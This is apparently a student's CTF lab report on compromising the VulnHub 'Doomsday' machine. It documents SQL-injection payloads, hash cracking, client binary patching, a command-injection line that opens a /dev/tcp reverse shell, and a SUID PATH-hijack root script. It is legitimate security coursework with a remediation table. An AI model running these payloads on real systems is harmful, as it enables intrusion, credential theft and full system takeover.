# IKB21403 – Vulnerability Analysis

## Doomsday CTF Lab: Full Exploitation and Root Compromise

| | |
|---|---|
| **Name** | Nur Auni Najiha Binti Mohd Zamri |
| **Student ID** | 52215125840 |
| **Class** | L01-B04 |
| **Course** | IKB21403 Vulnerability Analysis |
| **Lab platform** | VulnHub – Doomsday (by c0rruptedb1t) |
| **Attacker machine** | Kali Linux (VirtualBox) |

---

## 1. Introduction
---

## 1. Introduction

This report documents a full penetration test of the Doomsday CTF environment for Vulnerability Analysis. The engagement covers the complete attack chain from reconnaissance through to a **full root compromise of the external host `192.168.56.105`**.

The environment uses two virtual machines: `192.168.56.105` (external, web-facing) and `192.168.56.107` (internal "device" host, reachable only through `.105`). Testing was performed from a Kali Linux attacker inside an isolated VirtualBox host-only network. All screenshots are my own, captured from my own terminal during the session.

The assessment achieved root on `.105` through a long, chained exploit: a SQL-injection authentication bypass, database credential theft and offline hash cracking, mailbox enumeration, retrieval and **binary patching of a custom protocol client**, an authentication logic flaw, command injection, and finally a SUID `PATH`-hijack privilege escalation. The final objective flag is served by `flag.php`, which proxies the internal host `192.168.56.107`; disabling that device is the one remaining step (discussed in Limitations).

---

## 2. Lab Objectives

- Configure the VirtualBox host-only network and identify the lab machines.
- Enumerate open ports, services and the web application on the target.
- Identify and exploit vulnerabilities to gain an initial foothold.
- Escalate privileges to root on the target host.
- Document the full attack chain, findings and remediation.

---

## 3. Lab Environment

| Component | Details |
|-----------|---------|
| Attacker | Kali Linux 2026.3 running in VirtualBox |
| Targets | `192.168.56.105` (Doomsday Server, external) and `192.168.56.107` (Control/Device, internal) |
| Virtual network | VirtualBox Host-only Adapter |
| Host-only subnet | `192.168.56.0/24` |
| DHCP range | `192.168.56.101` – `192.168.56.254` |
| Kali host-only address | `192.168.56.102` (eth1) |

Both Doomsday VMs must run simultaneously. `192.168.56.107` is firewalled and only reachable through `.105`, as intended by the lab design.

---

## 4. Tools Used

| Tool / Command | Purpose |
|----------------|---------|
| netdiscover, nmap | Host discovery, port/service scanning |
| gobuster, feroxbuster, nikto, curl | Web enumeration |
| sqlmap (test), manual SQLi | Login testing and UNION-based injection |
| hydra, John the Ripper | Credential testing and offline hash cracking |
| Python poplib / raw sockets | POP3 mailbox enumeration |
| 7-Zip | Extracting the AES-encrypted dev package |
| objdump, xxd, dd | Reverse-engineering and binary patching |
| netcat | Reverse-shell listener |

---

## 5. Reconnaissance

### 5.1 Host Discovery
```
sudo netdiscover -i eth1 -r 192.168.56.0/24
```
Identified `192.168.56.105` (main target) and `192.168.56.107` (internal).

![Host discovery](images/01-netdiscover.png)
*Figure 1. Host discovery on the host-only network.*

### 5.2 Port & Service Scan — 192.168.56.105
```
sudo nmap -p- --min-rate 2000 192.168.56.105
sudo nmap -sC -sV -p 22,80,110,30109 192.168.56.105
```
| Port | Service | Notes |
|------|---------|-------|
| 22/tcp | OpenSSH 7.9p1 | |
| 80/tcp | Apache 2.4.38 | Title: "The Stheno Corporation" |
| 110/tcp | Custom POP3 | `+OK POP3 server ready` |
| 30109/tcp | Custom TCP service | replies `Verison Out Of Date` |

![All ports](images/02-nmap-allports.png)
*Figure 2. Full port scan.*

![Service versions](images/03-nmap-services.png)
*Figure 3. Service/version detection.*

---

## 6. Web Enumeration (Port 80)

The index page is a "doomsday countdown" branded **The Stheno Corporation**.

![Web page](images/04-web-countdown.png)
*Figure 4. The Stheno Corporation web page.*

```
gobuster dir -u http://192.168.56.105 -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
nikto -h http://192.168.56.105
```
Discovered: `/login/` (custom portal), `/phpmyadmin/`, `/resources/` (directory listing on), `/javascript/` (403), `flag.php`.

![Gobuster](images/06-gobuster.png)
*Figure 5. Directory enumeration.*

![Login portal](images/05-login-portal.png)
*Figure 6. The custom "Stheno Corporation" login portal.*

![Nikto](images/07-nikto.png)
*Figure 7. Nikto results (Apache 2.4.38, missing headers, phpMyAdmin).*

---

## 7. Exploitation

### 7.1 SQL Injection — Authentication Bypass
The login portal is vulnerable to a UNION-based SQL injection. Entering the following in the **Username** field (password: any) bypasses authentication and returns an administrator panel with a "Query Email" feature:
```
' UNION SELECT 1 -- -
```

![SQLi auth bypass](images/08-sqli-admin.png)
*Figure 8. SQL injection bypass — "Account Type: Administrator".*

### 7.2 SQL Injection — Database Dump
The "Query Email" field (`qUser`) is a second injection point. Dumping the `users` table (reproduced with curl against `/login/index.php`):
```
curl -s -b cookies.txt \
  --data-urlencode "qUser=x' UNION SELECT group_concat(username,0x3a,password SEPARATOR 0x0a) FROM users -- -" \
  --data-urlencode "search=Query Email" \
  http://192.168.56.105/login/index.php
```
This returned `username:MD5hash` pairs for users including `ella`, `cory`, `robert`, `jason`, `james`, `christopher`, `admin`, `SOP`.

![SQLi dump](images/09-sqli-dump.png)
*Figure 9. Dumping the users table via UNION injection.*

### 7.3 Offline Hash Cracking
```
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --format=raw-md5 --show hashes.txt
# → robert:dexter
```

![John crack](images/10-john-crack.png)
*Figure 10. Cracking the hashes — `robert:dexter`.*

### 7.4 Arbitrary File Read via LOAD_FILE
The same injection point allows `LOAD_FILE()`:
```
qUser=x' UNION SELECT LOAD_FILE('/var/www/html/login/index.php') -- -
```
The source revealed the **database credentials** (`admin : WAhYfKJYe4xHk58MvRBhUGtcL2a5sq`) and a **hidden dev-package download link**:
```
http://192.168.56.105/login/A4YzJuxf6RxxNQF9/SthenoDev.zip
```

![LOAD_FILE source](images/11-loadfile-source.png)
*Figure 11. LOAD_FILE reveals DB creds and the dev-package link.*

### 7.5 POP3 Mailbox Enumeration
Using `robert:dexter` against the custom POP3 service (via raw sockets, since the server is non-standard) retrieved 8 messages containing:
- Zip password: `5Ve4QVgqrtmCbBfwWDh6QyTz3baLf6`
- Dev-portal temporary password: `E3!fBv$3`
- Door code: `7589`
- Note that the Main Controller source was sent as a hidden attachment

![POP3 mailbox](images/12-pop3-mailbox.png)
*Figure 12. Robert's mailbox — zip password, dev password, door code.*

### 7.6 Retrieving the Dev Package
The package is AES-encrypted (zip "method 99"), so it was extracted with 7-Zip:
```
wget http://192.168.56.105/login/A4YzJuxf6RxxNQF9/SthenoDev.zip
7z x -p'5Ve4QVgqrtmCbBfwWDh6QyTz3baLf6' SthenoDev.zip
# → Project Atlas.pdf, STHENODEV.mp4, SthenoDevTool
```
`SthenoDevTool` is the client binary for the port-30109 protocol. Its version string is **`4.3.01`**, but client mode is deliberately disabled ("connecting with the client has been disabled").

![Dev package](images/13-devtool.png)
*Figure 13. Extracted dev package and the SthenoDevTool binary.*

### 7.7 Binary Patching the Dev Client
Static analysis (`objdump`) showed three deliberate roadblocks, each patched with `dd`:

1. **`Client()`** called `error("...disabled...")` instead of `ClientConnect()` — repointed the call at `0x3e3e` to `ClientConnect` (`0x6aa1`).
2. **`ClientHandshake()`** always jumped to `exit(241)` via an always-true check (`rand()%10 >= -1`) at `0x65fd` — NOP'd.
3. **`RecieveThread()`** called `close(sockfd)` before reading at `0x3c1f` — NOP'd.

```
cp SthenoDevTool SthenoPatched
printf '\xe8\x5e\x2c\x00\x00' | dd of=SthenoPatched bs=1 seek=$((0x3e3e)) conv=notrunc
printf '\x90\x90\x90\x90\x90\x90' | dd of=SthenoPatched bs=1 seek=$((0x65fd)) conv=notrunc
printf '\x90\x90\x90\x90\x90' | dd of=SthenoPatched bs=1 seek=$((0x3c1f)) conv=notrunc
./SthenoPatched -c 192.168.56.105
```
The patched client completes the `4.3.01` handshake and reaches the interactive **Stheno Software Dev Login** menu.

![Patched client menu](images/14-patched-menu.png)
*Figure 14. Patched client — successful handshake and server menu.*

### 7.8 Authentication Logic Bug → Shell Access
The server approves any account whose username has `1` immediately after a `+`, and stores passwords as `password+0`. Registering `hax+1` / `pw` and logging in with `hax+1` / `pw+0` yields an **auto-approved** account with a **Shell Access** option.

![Logic bug login](images/15-logicbug-login.png)
*Figure 15. Auto-approved account via the username `+1` logic flaw.*

### 7.9 Command Injection → Reverse Shell
The "Shell Access" feature passes input to `system()`/`popen()` unfiltered. With a listener (`nc -lvnp 4444`) on Kali:
```
ls; bash -c 'bash -i >& /dev/tcp/192.168.56.102/4444 0>&1'
```
This returned an interactive shell as the **`developer`** user.

![Reverse shell](images/16-reverse-shell.png)
*Figure 16. Reverse shell as `developer` on 192.168.56.105.*

### 7.10 Privilege Escalation — SUID PATH Hijack → Root
`~/sandbox/bin/codesigner` is SUID root and, in its error path, calls `date` without an absolute path. Hijacking `$PATH`:
```
mkdir -p /tmp/.evil
printf '#!/bin/bash\ncp /bin/bash /tmp/rootbash\nchmod 4755 /tmp/rootbash\n' > /tmp/.evil/date
chmod +x /tmp/.evil/date
export PATH=/tmp/.evil:$PATH
echo test > /tmp/test.txt
~/sandbox/bin/codesigner /tmp/test.txt   # runs our 'date' as root
/tmp/rootbash -p
id
```
Result: **`euid=0(root)`**, confirmed by reading `/etc/shadow`.

![Root](images/17-root.png)
*Figure 17. Root achieved — `euid=0(root)` and `/etc/shadow` read.*

---

## 8. Post-Root Finding — the Final Flag

`flag.php` on `.105` simply proxies the internal device host:
```php
<?php
$url='http://192.168.56.107/flag/flag.html';
$rawTime=file($url);
echo implode('',$rawTime);
?>
```
So the objective flag is served from `192.168.56.107` and only changes once the doomsday device there is disabled.

---

## 9. Findings Summary & Remediation

| # | Finding | Severity | Remediation |
|---|---------|----------|-------------|
| 1 | SQL injection (auth bypass + UNION + LOAD_FILE) in login portal | Critical | Use parameterised queries; remove `FILE` privilege from the web DB user. |
| 2 | Weak, crackable MD5 password hashes | High | Use salted modern hashing (bcrypt/argon2). |
| 3 | DB credentials & secret download link in web source | High | Keep credentials out of web root; restrict `/login/<secret>/`. |
| 4 | Credential-leaking custom POP3 service | High | Remove the service; never store secrets in mail. |
| 5 | Auth logic flaw + command injection in dev server | Critical | Fix the approval/parsing logic; never pass input to `system()`. |
| 6 | SUID binary trusts `$PATH` (PATH hijack) | Critical | Use absolute paths; drop the SUID bit. |
| 7 | Outdated phpMyAdmin 4.6.6 / Apache 2.4.38 | Medium | Update and restrict access. |

---

## 10. Limitations

- **Full root was achieved on `192.168.56.105`.**
- The **final objective flag** (served via `flag.php` → `192.168.56.107`) was **not** retrieved: the internal device host `.107` is firewalled (FTP rejects anonymous login, SSH closed), and its controller source (`DC.cpp` / `ICBM.cpp`) is encrypted with an unidentified scheme. Disabling the doomsday device on `.107` remains open work. No public write-up for this specific box exists to cross-check the final step.

---

## 11. Conclusion

This engagement demonstrated a complete, chained compromise of the Doomsday Server: from a SQL-injection foothold, through credential theft, mailbox enumeration, reverse-engineering and patching of a custom protocol client, an authentication logic flaw and command injection, to a SUID privilege escalation yielding **root on `192.168.56.105`**. The exercise reinforced the importance of chaining smaller weaknesses, understanding non-standard services at the binary level, and treating every input as untrusted. The only remaining objective — disabling the internal device on `.107` — is documented as outstanding work.

---

## 12. References

- VulnHub — Doomsday: 1 — https://www.vulnhub.com/entry/doomsday-1,413/
- GTFOBins (SUID/PATH abuse) — https://gtfobins.github.io/
- Tools: nmap, gobuster, nikto, sqlmap, hydra, John the Ripper, 7-Zip, objdump, netcat, Python
